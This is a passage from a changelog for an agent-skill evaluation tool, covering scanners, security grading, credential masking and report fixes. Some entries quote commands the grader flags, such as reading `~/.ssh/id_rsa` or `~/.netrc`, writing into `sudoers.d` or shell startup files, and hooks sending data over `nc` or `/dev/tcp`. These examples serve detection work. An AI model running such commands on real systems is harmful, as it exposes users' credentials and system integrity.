  "SkillSpector <version>, scan incomplete", and "what to fix" names the unresolved
  reference and says to fix it or validate the skill on its own.
- Copilot CLI `harness` results flag an empty or whitespace-only `description`
  (`CP-DESC-EMPTY`): Copilot lists the skill with a blank description, so the
  model sees only its name.
- NeMo Gym runs refresh the policy model key between arms when
  `SKILL_EVAL_NEMO_GYM_MODEL_API_KEY` is set to the same Vertex AI ADC token as
  `OPENAI_API_KEY`, so later arms no longer start with an expired token.
- NeMo Gym detached cleanup defers termination signals until teardown finishes,
  preserves cancellation over cleanup errors, and reaps adopted run-owned servers.
- The NeMo Gym section of the Tier 3 docs now shows how to install the pinned
  Gym commit in its own Python 3.13.14+ environment.
- Native NeMo Gym project skill projections run after authored image instructions
  and final workspace resets, even when an earlier layer already copied skills.
- The NeMo Gym example in the Tier 3 docs points the policy model at an OpenAI
  Responses endpoint instead of NVIDIA Build, which cannot serve Codex.
- Native NeMo Gym OpenCode evaluations project staged skills into the task workdir
  so skill discovery works with Gym's isolated home and configuration directories.
  Baseline tasks use the same layout without the target skill.
- NeMo Gym doctor isolates its anonymous endpoint probe, honors proxy settings
  without forwarding credentials, and reports proxy authentication and gateway failures.
- Native NeMo Gym doctor now checks policy endpoint reachability with a bounded,
  unauthenticated HTTP probe and actionable connection-failure guidance.
- Native NeMo Gym teardown now completes its cleanup progress stage after a
  successful stop, instead of reporting an interrupted cleanup on cancellation.
- Native NeMo Gym cleanup now also stops run-owned detached server processes
  after startup timeouts, interruptions and early exits, without targeting other runs.
- Published documentation links use page routes so readers can navigate between
  setup, report interpretation, recovery and the reference pages.

- NeMo Gym results reject verifier rewards that identify a different staged
  case and retain custom grader explanations in collected results.
- The Copilot CLI `CP-NO-FRONTMATTER` finding and the plugin component findings
  of `harness-check` no longer show internal test notes in their messages.
- No-baseline Tier 3 reports no longer describe an intentionally skipped
  baseline as incomplete execution or mismatched score contracts. Completed
  with-skill attempts retain their results, with lift explicitly not measured
  because no baseline was run.
- Success-detail metadata keeps the terminal's default text color. Values such
  as `grade=B` stay visible in the default blue Windows PowerShell console.
- The behavior judge's FILE CHANGES evidence now covers Codex `apply_patch`
  calls. Codex passes its patch as a single `input` argument, which the write
  evidence helpers did not read, so a Codex patch contributed no FILE CHANGES
  entry and its contents survived only in the compact tool history -- the
  section budgeted last, and so the first dropped when the bundle is trimmed.
  The helpers now take the changed paths from the patch's `Add File`,
  `Update File` and `Delete File` headers, naming every file a multi-file patch
  touches rather than letting the first stand for the rest, and keep the patch
  text itself as the write body. A headerless or malformed `input` is left
  alone, so a shell source string is not reported as a file change.
- The NVIDIA Build bridge preserves reported input, output and cached token
  usage in Anthropic Messages and Responses API replies. Anthropic replies use
  schema-required zero defaults for missing input/output fields and clamp
  uncached input counts at zero; Responses usage remains absent when unreported.
- Automatic SkillSpector selection now verifies the pinned release on first use
  and falls back to the verified managed wheel for a different or unverifiable
  version. Discovery stays free of subprocesses, version probes omit provider
  credentials and respect the caller timeout, and explicit executable overrides
  remain available. Doctor reports the path and source selected by the probe.
- `health-check --tier 1` (and `doctor --tier 1`) labels a scanner that
  SkillEvaluator provisions itself: `(uv tool run)` for SkillSpector and
  `(managed)` for the downloaded Gitleaks binary. Before, the Gitleaks row
  ended in `(from None)` and the SkillSpector row named
  `SKILLEVALUATOR_SKILLSPECTOR_PATH` although no override was set.
- Tier 3 case recommendations treat required judge failures as unscored
  evaluation problems, with advice to check judge configuration and provider
  availability. Failed judging is no longer counted twice or blamed on the
  skill, including for negative controls; genuine scored failures retain their
  existing advice.
- The comments-only consumer template now grants its required read and PR-comment
  permissions only to the comment job, with no workflow-wide token permissions.
- Ctrl-C during a reusable Tier 1 workflow run is no longer missed when it
  arrives while a scan is starting. The runner waited for scan results with no
  time limit, and on Linux the interrupt could be handled on a scan thread,
  which did not wake that wait; the run then went on until a scan ended. The
  runner now checks for the interrupt every 0.1 seconds.
- In local mode, the offered OpenCode install now pins OpenCode 1.19.5, the
  release Harbor and CI install, instead of whatever npm resolves as latest.
  Claude Code and Codex installs were already pinned.
- The behavior evidence gate no longer keeps a score for an expectation that
  names an observed artifact but also asks for something only the final answer
  could show. "Writes `report.py` and explains why each column was dropped" was
  treated as settled by the artifact alone, so a case kept a score whose second
  half was never checked. Every clause of an expectation must now name a
  checkable artifact of its own; one that does not keeps the gate, as a wholly
  prose expectation already did.
- Tier 3 recommendations preserve the configured pass threshold when an
  incomplete condition has no pass-rate summary, so scored attempts below that
  threshold still receive failure advice.
- SARIF `artifactLocation.uri` values percent-encode a `%` in a file name as
  `%25`. A file such as `a%20b.md` no longer shares the URI of `a b.md`, and
  `100%.md` no longer produces an invalid URI.
- Reports no longer fail on Linux when a skill file name is not valid UTF-8
  (#525). Finding IDs, HTML issue keys, the written HTML, JSON, Markdown and
  SARIF reports, the CI workflow scripts that re-render retained reports, and
  generated `evals/evals.json` datasets accept the surrogate-escaped name
  Python gives such a file. The SARIF `artifactLocation.uri` percent-encodes
  the name's original bytes (`caf%E9.md`).
- Native NeMo Gym Claude Code runs now bind the selected policy model server,
  supply its placeholder credential, pin the sandbox runtime and enable project
  skill discovery in both arms, including when Gym uses a private Claude
  configuration directory.
- SARIF `artifactLocation.uri` values stay valid for more paths. A
  repository-relative path whose first segment contains a colon, such as
  `notes:v2.md`, gets a `./` prefix so it no longer reads as a URI scheme. A
  path outside the workspace is written as an absolute `file:` URI instead of
  a bare file system path, and a symlink in the workspace that points outside
  it keeps the link's repository-relative path.
- Accuracy and Behavior judge prompts clarify that explicit final-answer formats
  apply to the entire final response, independently of correct values in tool
  output or references. Scoring and thresholds are unchanged; an Accuracy format
  failure alone can still score 0.8 and pass the default threshold.

- Allow grader-validation suites to use validated dataset `checks`, including
  anchored `output_matches` rules, instead of rejecting the entry field before
  running the verifier. Document exact-format declarations and the measured
  limitations of natural-language format judging.
- An author value is no longer rejected for containing a Unicode joiner. The
  character guard matched all of category `C`, so ZWNJ (U+200C) and ZWJ
  (U+200D), which Persian, Arabic and Devanagari names need to render, plus a
  soft hyphen and any code point unassigned in the running interpreter's
  Unicode data, all failed `SCHEMA.author_format` at HIGH under both bundled
  profiles. The guard now rejects controls, surrogates and private-use code
  points plus the bidirectional marks, embeddings, overrides, isolates and the
  byte-order mark, and its message says so. An unassigned code point no longer
  makes the verdict depend on the interpreter's Unicode version.
- A bare email address whose domain has no dot, such as `root@buildhost`, is
  reported as a malformed author rather than as "Author has no email address".
  The bare-email pattern required a dotted domain, so an intranet address took
  the plain-attribution path. The discriminator is now a word character on each
  side of the `@`, which still leaves a social handle such as
  `Jane Doe (@jdoe)`, a bare `@jdoe` or `Platform Team @ Example` alone, and
  now also catches a non-ASCII local part.
- Hermes Docker runs with NVIDIA Build now validate `NVIDIA_API_KEY` during
  Harbor preflight, matching the credential used by the runtime instead of
  inheriting an OpenAI key requirement. Unrelated provider keys do not satisfy
  the check.
- An advisory carried from a passing skill into a collection result now names
  the skill it came from, in its location and in `metadata.collection_skill`.
  The findings were preserved but attributed to nothing, so a collection run
  could not say which member produced one. The per-skill roll-up also stops
  reporting "All schema and structure checks passed" next to a list of that
  skill's advisories.
- A `catalog-summary.json` entry lists the catalog-wide findings behind its
  verdict under `catalog_findings`. The duplicate `metadata.id` check already
  failed the member and bumped its `severity_counts`, but a catalog validates
  each skill on its own, so nothing in that skill's output said what caused
  either.
- Native Codex plugin loading now recognizes Harbor launches prefixed with
  empty credential assignments, preserving credential isolation while running
  plugin setup before the agent. These launches previously failed after the
  task with a missing native-launch error.
- Folder validation preserves author and metadata ID advisories from passing
  skills. Catalog summaries include duplicate ID severity counts and consistent
  member verdicts, while explicitly labeling linked reports as single-skill
  results and retaining their independent verdicts.
- Behavior checks no longer score a final answer that the evidence limits
  shortened. The final-response allowance rises from 800 to 8,000 characters
  and the default behavior evidence budget from 8,000 to 12,000, so an ordinary
  answer reaches the judge whole instead of losing its middle; the user request
  keeps a reserved section of up to 2,000 characters ahead of the optional
  exploration output in the compact tool history, which also repeats the
  request at its head. The `behavior_check` evidence record now reports whether
  the required evidence is complete, and which sections are incomplete, not
  only whether something was dropped. When the final answer still cannot fit
  and the deterministic verified facts do not already settle every expected
  behavior, the judge returns an explicit evaluation error and no behavior
  score, rather than grading the evidence loss as a behavior failure.
  **That case then has no overall score at all**: an unscored metric that is
  not "not applicable" leaves `overall_score` null, so such cases drop out of
  any gate or comparison keyed on it until the limits are raised or the case is
  shortened. A case whose expected behaviors are all confirmed by the verified
  facts keeps its score, because the missing text cannot change the outcome.
  `SKILL_EVAL_BEHAVIOR_FINAL_RESPONSE_LIMIT` and
  `SKILL_EVAL_BEHAVIOR_CHECK_BUDGET` are both honoured exactly as set, in
  either direction. Note that the final-response limit also caps the reserved
  user-request section when it is set below 2,000, and that a check budget too
  small to hold the final response beside some tool history is logged as a
  warning rather than quietly raised — lower the final-response limit with it.
- OpenCode bash tool observations retain recorded shell exit codes in Harbor
  trajectories. Declarative `command_succeeded` checks can now distinguish
  successful commands from nonzero exits; missing exit codes remain not checked.
- `judge_attempts.json` now masks `Cookie` header values, credential flag values
  (`--token`, `--password`, `-u user:password`, `--cookie`) and keys such as
  `sk-proj-...` that start a line in JSON-escaped text, as in RAGAS prompts and
  replies. A line break there is the two characters `\n`, and these values were
  saved in clear after it or after an escaped tab (`\t`). That includes the
  value on a line whose flag or header name was masked together with an unquoted
  credential value that ends the line before and reads on through the escape
  (`--password ...\n--token ...`). Only that value is masked; other copies of it
  in the text stay as they were. Judge and security finding evidence also masks
  a double-quoted `-u user:password`, MySQL `-p` or `.netrc` password value, and
  the value in an argv list such as `["tool", "--password", "..."]`, when JSON
  escapes the quotes (`\"...\"`), as in the tool-call arguments every judge
  prompt holds; these were saved in clear.
  A RAGAS `replied` entry for a reply with no text and no tool call, such as a
  refusal or a content-filter stop, now saves the whole reply body instead of an
  empty reply.
- Judge evidence (`judge_attempts.json`) and security finding evidence now mask
  credentials whose quotes are escaped twice or three times, as when a RAGAS
  request repeats a tool call's JSON arguments as JSON, and single-quoted values
  whose quotes are escaped once or twice, as in Python source, JSON or not.
  - Newly masked: an argv element after a credential flag, `-u`, `-b`, or a
    `login` or `sshpass` `-p`
    (`[\\\"tool\\\", \\\"--password\\\", \\\"...\\\"]`, or
    `[\'tool\', \'--password\', \'...\']` in a quoted Python list), which was
    saved in clear. An attached `-p...` after a `login` or MySQL client element,
    which was saved in clear when escaped twice or in a JSON-escaped quoted
    Python list (a quoted Python list that is not JSON-escaped already masked
    it). A double- or single-quoted value after a credential flag, `-u`, `-p`,
    `.netrc` `password`, `aws configure set`, `git config`, `npm config set` or
    `curl -b` (`--password \\\"two words\\\"`, `--password \'two words\'`,
    `curl -u \'user:...\'`) and a JSON member such as
    `\\\"password\\\": \\\"...\\\"`, which were saved in clear or with only
    their first word masked.
  - How: the text is also read with one, then two levels of string escapes
    removed (`\\`, `\"`, `\'`, `\/`, `\n`, `\r`, `\t`, `\uXXXX`, inside a quoted
    string or not). What the same patterns mask in a reading is masked in the
    saved text too, where the text kept around it places it for certain, so a
    value escaped again is masked as it is when escaped once, also where the
    patterns mask more than a credential (`"total_tokens": self.total_tokens,`
    in a Write call a RAGAS request repeats). Markers are only added: the text
    as written is masked exactly as before. A value in a reading ends at a quote
    that ends a string of the text it was read from, and `\\"` ends a string, as
    in JSON, so JSON inside a Python `repr`, where `\\"` is an escaped quote, is
    masked as before.
  - Still kept: values in text escaped more than three times; single-quoted
    values whose quotes are escaped three times; values in text that holds a NUL
    character, which is not read again (an escaped `\u0000` is read as written);
    the part of a value that once-escaped text keeps, such as the words after
    the first in `"password: \"two words\""` at the start of a JSON string; and
    the words after an escaped quote in a quoted Python argv value
    (`[\'--token\', \'a\\\'b two\']`).
  - Known over-masks: `{"command": "mysql -u root -p", "timeout": 30}` is saved
    as `-p<redacted>timeout": 30}`, as before, and now also when escaped twice
    or three times. The judge's line pass can still mask the JSON after a value
    on a piece that starts inside a string
    (`{"command": "run(['C:\\\\tmp\\\\']); password: ...", "note": "keep me"}`
    loses `"note"`). And as escapes are decoded outside strings too, in text
    that was never escaped, an escape that leaves a quote unmatched in a reading
    can mask the rest of its line after a later credential assignment
    (`export GITHUB_TOKEN=$(...)`, `password: ...`): a `\n`, `\r` or `\u000a`
    inside a quoted string (`printf '%s\n'`, `tr -d '\n'`, `echo "a\nb"`,
    `cd "C:\repo\x"`), or an odd number of `\"` in a double-quoted string
    (`echo "it\"s"`). Finding evidence can then lose the `curl` or `rm` the
    finding is about. Judge evidence already lost the rest of
    such a line after a `\n`, `\r` or `\t` escape, and now also loses it after
    an odd `\"` or a `\u000a`.
  - Cost: text with a backslash is masked up to three times, in time and memory
    linear in its length. Judge evidence takes two to four times as long to mask
    (about 0.2 s instead of 0.06 s for a 70 KB RAGAS prompt of Bash calls), and
    up to about eight times as long on adversarial text. Peak memory can grow by
    about 250 MB per MB of input for one long quoted value escaped twice, as the
    patterns then read that value decoded.
- Tier 3 tasks with Compose sidecars no longer fail with `Docker Compose
  interpolation variable ... requires protected execution state` because the
  shell exports a short flag with a sensitive-looking name. A host variable such
  as `XDG_SESSION_ID=3` or `MY_AUTH=1` made the sidecar check refuse every
  Compose value containing that character, for example `python:3.13-slim` or
  `127.0.0.1`. Host values shorter than eight characters now match a Compose
  value only when the two are identical, as the trusted Compose client check
  already does. Host values of eight characters or more, and sensitive-named
  values a task declares for its main container, are still refused anywhere
  inside a Compose value.
- Code Risk Analysis reports Semgrep file-level parse errors as one partial-scan
  error that names up to 20 unparsed files, relative to the skill and with the
  line of the first error, instead of the first three truncated messages. The
  check stays `incomplete` because Semgrep skips the code it cannot parse. The
  JSON report lists the files in `semgrep_unparsed_files` (up to 1,000, with
  `semgrep_unparsed_files_omitted` counting the rest); other Semgrep errors are
  reported as before.
- Failed native skill lookups no longer count as activation when the tool reports
  that the skill was not found or unavailable without explicit error metadata.
- Tier 3 terminal, JSON, HTML, and benchmark reports now retain declarative-check
  coverage per agent and arm, including passed/failed counts, judgments,
  not-checked reasons, and the behavior-score denominators.
- The supporting Tier 3 Pass@k table displays an unavailable or skipped
  baseline rate as `N/A`, preserving an observed baseline rate of `0%`.
- Tier 3 budget summaries disclose measured usage above configured limits,
  including after the final admitted attempt, and identify incomplete usage.
  Additive `budget.observed_overruns` metadata is separate from admission
  `status`; limits are checked between logical admission units, so a completed
  run can exceed a cap without becoming partial or failed.
- Tier 3 suggestion prompts qualify evidence by its owning case or trial, so
  citations resolve to that case's excerpts regardless of trial order. Metric
  findings cite only evidence from cases contributing to the reported outcome;
  references with missing or ambiguous ownership are rejected.
- Grader qualification reports null behavior-step results with a matching
  `not_checked` expectation as insufficient evidence instead of errors. Raw
  scores and unjudgeable rates are unchanged.
- Tier 3 cost budgets now retain user price-file provenance, actually applied
  rates, and attempt counts by cost derivation. Budget summaries distinguish
  agent inference accounting from billed spend and document excluded charges;
  cost limits remain admission boundaries, not hard currency ceilings.
- Tier 3 token usage rows are now validated against the evaluation dataset's own
  case IDs. Every case row uses one of those IDs at most once, and an attempt
  whose only name is Harbor's 32-character cut of a case name is attributed to
  that case, so missing telemetry stays with the canonical case instead of
  splitting into a row of its own. A row that still cannot be matched is marked
  as an unverified case ID in every report and recorded under
  `token_usage.case_id_validation`, rather than being shown as coverage of a
  dataset case; a table that shows no such row, because it renders no case rows
  or its row caps dropped them, names the unmatched case IDs instead. Hidden
  case names receive the same Markdown escaping, publication-label masking and
  terminal secret redaction as visible rows, before their displayed length is
  bounded.
- Tier 3 case actions preserve dataset expectations and assertions, rejecting
  requirement-weakening model advice in favor of deterministic remedies.
  Recommendations identify model-written actions and record when generation
  failed or unsafe advice was replaced by a fallback.
- Tier 3 token usage per case, per agent and over all agents now counts each
  attempt in the case it belongs to. An unscored attempt of a native task whose
  `[metadata] entry_id` differs from its directory joins that case's row
  instead of a row of its own; the collector records the case in the attempt's
  `failure.json`. A scored attempt whose trajectory recorded an invalid cache
  counter is no longer counted with 0 cached tokens: it adds no tokens, and
  the trial names the counter in `invalid_token_counters`. A case that a run
  budget cut short expects only the attempts the budget admitted, so its row
  is no longer partial with missing attempts. `tier3 evaluate` prints the
  agent token sums for a run whose arms all failed, and once the report
  payload left the case rows out, the terminal tables say that no report has
  them instead of naming the report files. `tier3 evaluate` names only the
  reports the run wrote, so a NeMo Gym run no longer points at a
  `tier3-benchmark.md` it never writes.
- The Tier 3 security scan no longer scores an agent clearing its own output
  directory as a destructive command. One literal, recursive and forced `rm` of
  a path inside `/workspace/output` or an output directory established by the
  trusted staged runtime configuration is cleanup. A tool call's first or
  later `cwd`/`workdir` and shell directory changes cannot establish another
  owned root. The directory itself, sensitive or protected paths, compound,
  globbed, parent-escaping or dynamic forms retain conservative scoring.
  After observed symlink creation, only an unadorned direct leaf can qualify;
  unknown command directories cannot qualify. Literal quoting is inert
  because expansions and escapes are rejected before operands are parsed.
- Tier 3 reports now use final run-budget accounting, including when rebuilding
  saved runs with stale configuration snapshots. Terminal, HTML, and benchmark
  reports show budget exhaustion, not-run attempts, overruns, and unverified
  usage. Budget-stopped runs have an incomplete summary verdict; admitted
  scores remain visible and their lift is not a complete-run skill-effect claim.
- Tier 3 security grading no longer reads a shell startup file as written
  when a command only sources it, or names a longer path that contains its
  name without a redirection, `tee` or `sed -i` into that path:
  `source ~/.bashrc; npm test 2>&1 | tail -20` and
  `source /opt/conda/etc/profile.d/conda.sh && python train.py 2>&1` scored
  Security 0.0 and now score 1.0, in both the host checker and the bundled
  Harbor verifier, while `echo x > /opt/conda/etc/profile.d/x.sh` and
  `cp -t$ROOT/etc/sudoers.d /tmp/agent 2>&1` still score 0.0. This amends the
  0.9.0 note that every command that scored 0.0 in 0.8.0 still does; most
  other commands the 0.8.0 rule flags, such as `cat ~/.bashrc 2>/dev/null`,
  still score 0.0.
- The Tier 3 security scan no longer reads the license URL in a source file's
  copyright header as data exfiltration. A `http://` or `https://` URL on a
  comment line of a license or copyright notice is prose within recognized
  shell comments and bounded, simple literal file-write actions (`cat`, `tee`
  or `apply_patch` heredocs). Expanding shell strings and heredocs cannot claim
  an inert notice context. Other URLs, including docstring links, and mixed or
  uncertain shell actions retain conservative oversized-action handling. A
  curl, wget or httpie word keeps its meaning wherever it appears, including
  inside a notice; executable shell leaders cannot borrow a notice either.
- A failed Tier 3 execution (for example a backend launch failure) now marks the
  report payload, its summary and the affected agents as failed with their
  errors, instead of only the top-level `result.json`. A report re-rendered by
  `tier3 view` reads the status from the run's `result.json`. Scores from the
  completed trials are kept.
- Concurrent Tier 3 budget admission now serializes one calibration unit,
  reserves in-flight work using the largest measured per-attempt usage, and
  waits for fresh accounting before admitting more work. Units whose estimates
  exceed remaining capacity are denied even below the measured cap; budget
  summaries and metadata distinguish estimate-based exhaustion. An attempt can
  still exceed its estimate, so caps are not hard ceilings.
- Skill activation now credits a SKILL.md read wrapped in a shell, such as
  `/bin/bash -lc 'cat skills/x/SKILL.md'`, which some agent harnesses record
  instead of the bare command. Searches inside a wrapper (`bash -c 'grep SKILL
  config.json'`) are still not counted.
- The Tier 1 Gitleaks secret scan now reads authored eval files, including
  `evals/evals.json`, graders such as `evals/grader.py`, and `evals/files`
  inputs, so a credential committed there is reported. Generated Tier 3 output
  in `evals/results` is still skipped, and so is every file under a `tests/`,
  `examples/`, `fixtures/`, or `mocks/` folder, or the singular form, such as
  a Harbor task grader in `evals/harbor/<case>/tests/`. To keep an intentional test token, add a
  `gitleaks:allow` comment on its line or list the finding in a
  `.gitleaksignore` file at the skill root.
- Tier 3 reads the native Codex wrapper that runs a literal command array
  through `.map`, so a skill read batched that way is graded instead of scoring
  as an unsupported wrapper. The decoder stays a bounded static one: every array
  element is still a literal, the callback may only hand that element to one
  named tool, and a reused or shadowed binding, a changed index or payload, a
  computed key or tool name, or a duplicate, missing, extra, reordered or
  truncated result record leaves the whole wrapper unsupported. Each command is
  matched to the settled result at its own position and carries that result's
  own exit code or rejection. The form that prints inside the callback settles
  out of array order, so it is read only for a single command and otherwise
  stops grading rather than guessing which result belongs to which command.
  That inline form is graded only on evidence it actually produced: the callback
  must `await` the call, because an un-awaited one prints a pending promise
  rather than the tool's result, and it must print something, because
  `Promise.allSettled` swallows a rejection and would otherwise let a call that
  never ran exit cleanly and read as a successful command.

- A Tier 1 security scan keeps a SkillSpector `partial` report `INCOMPLETE` when
  its only ledger row is a referenced image but its `references` list records a
  `missing` reference on a line without a ledger row, an `ambiguous` reference,
  or a list flagged as truncated with a key that ends in `_truncated`, such as
  `ledger_exceptions_truncated`. Such a report no longer passes with the image
  warning alone, because nothing reads the line of that reference for a file
  left out of the scanned copy.

- `validate` Tier 1 output: when only the `--llm` / `--llm-verify` stage
  can't run, `what to fix` gives the exact `export` lines for the missing
  provider or key instead of a scanner install or `--skip security`, and the
  scanners row keeps the scanner version (`SkillSpector 2.12.0, LLM didn't
  run`). A missing SkillSpector or a rejected baseline under `--llm` still
  gets the scanner fix, and a `SKILLSPECTOR_PROVIDER` adapter set directly
  gets advice for its own key instead of the public provider's. The summary
  row now also gives the sub-check count (`9/10 checks passed (22
  sub-checks)`). It counts validators, as the `Tier 1: 9 of 10 checks passed`
  verdict line under it does, so the two agree, including with `--skip` and
  `--fail-fast`.

- A Tier 1 security scan with SkillSpector v2.12.0 or later no longer stops as
  `INCOMPLETE` ("Security Scan didn't run") with
  `hooks/hooks.json [static; opaque_content; analyzers=bundled_execution_surface]`
  when the scanned skill, folder or hooks-only plugin has an ordinary command
  or HTTP hook, one SkillSpector does not report as sending hook content to a
  remote host (BH2). SkillSpector cannot model what such a hook does with its
  input, so it reports the analysis as `partial` although the scan finished,
  and its findings cannot show that the hook is safe: a hook script that sends
  its input over a socket, `nc` or `/dev/tcp` gets no blocking finding. The
  scan now fails with the Critical `skillspector_hook_payload_unverified`,
  which names the manifest, such as `hooks/hooks.json` or
  `.claude/settings.json`, and a gate failure that neither a `--policy`
  severity override nor `--llm-verify` clears. Only removing the hooks passes
  the check. The other findings and the `--llm` stage are reported as for any
  complete scan, and a folder scan goes on to the next skill. This applies
  only to SkillSpector's nonfatal, whole-file row on a manifest whose BH1
  finding says its hook payload is `unmodeled`, also under a baseline, and
  only when the report accounts for the row exactly. This covers only
  manifests and hook evidence the scanner reports, without claiming coverage
  for inline plugin-manifest hooks or other unreported hook locations.
  SkillSpector records the same row for a manifest it read only in part:
  with v2.13.4, whose row counts
  the records it read, a manifest with a record that is not a parsed hook
  declaration, such as a skipped handler or a permission rule, stays
  `INCOMPLETE`; with v2.13.3, only a BH1 with 2,048 or more declarations does,
  and a partly parsed manifest gets the Critical. The rest of the report is
  judged as before: missing references and referenced images are still
  accepted with their warnings under the rules above; the v2.13.3 missing-path
  reference caveat that is accepted from the report alone does not apply
  beside the hooks, because it reads the whole report. Any gap those rules do
  not accept, such as a missing reference in a scan without a known target or
  in a skill that `validate` or `security-scan` checks on its own inside a
  folder or plugin, still records the SkillSpector scan as incomplete
  (`incomplete_scans` in the JSON report, and publication eligibility
  `Incomplete`), with an error that names only that gap. The check itself is
  reported as `FAIL`, not `INCOMPLETE`, because the Critical and its gate
  failure are a confirmed failure, also when a `--policy` override lowers the
  Critical. With SkillSpector v2.13.4, a hook with a `"timeout"` key also gets
  a `static_parse_limit` row on the manifest, so that scan is recorded as
  incomplete in the same way. In the terminal Tier 1 summary, "what to fix"
  for a check that failed beside an incomplete scan also lists its other gate
  failures, after its first one and any unresolved file reference, so it
  shows the hook gate failure, not only the error for the gap.

- `validate` no longer repeats its header box in short terminal windows or
  when a log warning prints mid-run. Only the tier that is still running is
  redrawn; the header and finished tiers print once, and log records print
  through the live view's console. The progress line now prints once, above
  the final verdict.
- Tier 3 security grading now handles more cases, on top of the 0.9.0
  home-directory spellings fix. A home path in the default word of a
  `${VAR:-word}` or `${VAR-word}` that starts a path word now matches, so
  `cat "${SSH_KEY:-$HOME/.ssh/id_rsa}"` and
  `echo x >> "${GIT_CONFIG:-$HOME/.gitconfig}"` score Security 0.0 (1.0 in
  0.9.0), while `cat backup-$HOME/.netrc` and
  `cat backup-${X:-$HOME/.netrc}` keep 1.0. The quoted strings that
  bound a redirection, `tee`, or `sed -i` target are found as the shell finds
  them: an escaped `\'` opens none, a quote in a `#` comment pairs only
  within its line, and one in a here-document body never pairs past the
  body. So after `# Show what's in the profile`, the read
  `echo '--> zprofile'; cat ~/.zprofile; echo '--> done'` now scores 1.0
  (0.0 in 0.9.0), and `sed -i '/old-path/d' $HOME/.zprofile` scores 0.0
  (1.0 in 0.9.0). A redirection, `tee`, or `sed` inside a quoted string or a
  comment no longer hides the writes after it, so
  `echo "Step 1 -> check"; echo x >> "$HOME/.zprofile"` scores 0.0. The
  `view` command of `str_replace_editor` or `str_replace_based_edit_tool` is
  checked as a read, like a `Read`: a view of `/root/.gitconfig`,
  `/root/.bashrc`, or `/etc/sudoers` scored 0.0 in 0.9.0 and now scores 1.0,
  and a view of a credential store such as `~/.netrc` still scores 0.0. Both
  the host checker and the bundled Harbor verifier apply the fix.
- `BENCHMARK.md` now shows the evidence and the policy that decided its overall
  verdict. The card used to print `Overall verdict: PASS — Recommended for
  publication` with nothing behind it, so a reader who saw an agent with no
  dimension scores and another agent below the documented 40% FAIL boundary had
  no way to tell why the gate still passed. A "Why This Verdict" block under the
  callout now names the rule that fired, the Tier 3 evidence state with its
  publication policy, each blocking reason, and, per agent, what the dimension
  gate read: which agent passed every dimension, which dimension fell below the
  FAIL or PASS boundary, and which agent the gate did not count, naming the
  excluded arm when the run recorded one. A PASS that rests on one agent while
  another fails a dimension now says so. The block is rendered from the same
  publication assessment the printed verdict is projected from, and from the
  per-agent breakdown the Tier 3 dimension verdict folds, so it cannot describe
  a different decision. Optional or skipped Tier 3 runs are explained using
  their recorded policy, and threshold-adjacent scores retain enough precision
  to stay in their actual verdict band. No verdict changes.
- `--tolerate-baseline-timeouts` (added in 0.9.0) now follows its own rules
  in the printed run verdict, in the notes of both reports and during result
  collection. The `RUN QUALITY VERDICT` line that `tier3 evaluate` prints
  reads the same agents as the run verdict, so a tolerated agent that passes
  no longer prints PASS beside a complete agent that fails or never
  activated the skill; the line now reads FAIL or INCONCLUSIVE, as the
  reports do. `BENCHMARK.md` and `report.html` now keep the "Needs
  attention" note and the `Baseline incomplete` line for each tolerated
  agent also when a cost limit leaves the best agent's attempts short; both
  reports used to leave them out in that case. `report.html` also keeps the
  note when its overview reads Inconclusive because the complete agent never
  activated the skill. An output-token count past the JSON-safe integer
  range (above 2^53 - 1) in a timed-out attempt is no longer progress
  evidence; with no other in-range count for that attempt the agent is
  refused as `no_progress_evidence`, where result collection used to stop
  with `browser-unsafe JSON integer` and write no `result.json` or report.
- The PII scan no longer reports link-local `169.254.x.x` addresses, such as the
  cloud instance metadata endpoint `169.254.169.254` and the ECS credentials
  endpoint `169.254.170.2`, as non-RFC1918 IP addresses; its advice to use a
  private IP cannot apply to them. Other addresses outside the excluded ranges,
  including `169.25.x.x` and `169.255.x.x`, are still reported. A
  `--pii-waivers` entry that accepted such an address now matches no finding,
  so it is reported as a LOW `stale-pii-waiver` instead of an INFO
  `applied-pii-waiver` and can be removed.
- A Tier 3 trial that fails because Docker has no free network address pools
  now names that cause, and how to clean up, right after the exception type in
  its failure reason, which used to cut Docker's error off after the long
  Compose command. The documented cleanup for interrupted or killed runs now
  also lists and removes the trials' leftover Compose networks, which are what
  use up the pools.

- A native Codex `exec` wrapper that calls the freeform `apply_patch` tool with
  the patch as a bare string is decoded instead of being discarded. The bounded
  statement grammar read every argument as an object literal, so
  `const r1 = await tools.apply_patch("*** Begin Patch\n...");` followed by
  another call made the whole wrapper
  `unsupported_native_codex_exec_wrapper`: the patch and its sibling calls went
  ungraded, although the same wrapper written as
  `tools.apply_patch({input: "..."})` decoded. A single- or double-quoted
  string is now read as that tool's `input`. Nothing is interpreted: a template
  literal, a concatenation, an extra argument, an unterminated string and a
  bare string passed to any other tool are still rejected, and the object path
  keeps its character gates unchanged.
- A tool call the harness reports as exiting 0 is no longer recorded as failed
  because its output holds error words. An agent that read a document *about*
  errors, such as a `SKILL.md` headed `# Troubleshooting: command not found`,
  lost that call's component activation in the plugin component signals. An
  explicit zero exit status in every correlated result's header now passes the
  call, as a harness success flag already did. Only the harness's own header
  lines are read, so a body that spells `exit_code=0` still reports nothing,
  and a result with no exit status, or a non-zero one, is judged by its text
  exactly as before.
- Add `SKILL_EVAL_LLM_REFUSAL_FALLBACK_MODEL` to set the model that Claude 5.5
  or later requests name as the server-side refusal fallback, or to turn it off
  with `none`, `off`, `disabled`, `false` or `0`. The Claude API answers HTTP
  400 (`'claude-opus-4-8' is not a valid fallback target for
  'claude-sonnet-5-5'`) when the fixed `claude-opus-4-8` target does not suit
  the request model, which made such a model unusable for LLM checks and as a
  Tier 3 judge. A fallback equal to the request model is no longer sent. The
  default is unchanged. The Harbor verifier receives the variable like
  `LLM_JUDGE_FALLBACK_MODELS`; its Bedrock refusal retry uses it too, adding
  the judge model's geography prefix to a bare name and using a full Bedrock
  ID as given. The reusable CI workflows do not take the variable.

- When the default report directory cannot be claimed, the error now gives
  the reason and the way out: `Cannot safely reserve default report output
  directory: <dir> (<reason>). Choose a report directory with
  -o/--output-dir.` Before, it named only the directory. This happens when
  both `reports/` and `<skill>-reports/` hold files written under another
  ownership key, for example from containers that each start with a fresh
  home directory. The refusal itself is unchanged, and `docs/reports.mdx`
  explains it.
- When the terminal refuses one of the plan lines printed before the
  interactive Tier 3 progress view's table first appears, such as a write that
  would block, a line now says that the run continues, as when drawing the
  table fails. When the terminal still refuses writes then, the line saying
  that the run went on is printed instead, when the run ends, so only one of
  the two appears. When the terminal takes the writes before that line and
  refuses only the line itself, a stream that keeps what the terminal refused,
  as standard error does, sends that line when the run ends in place of the
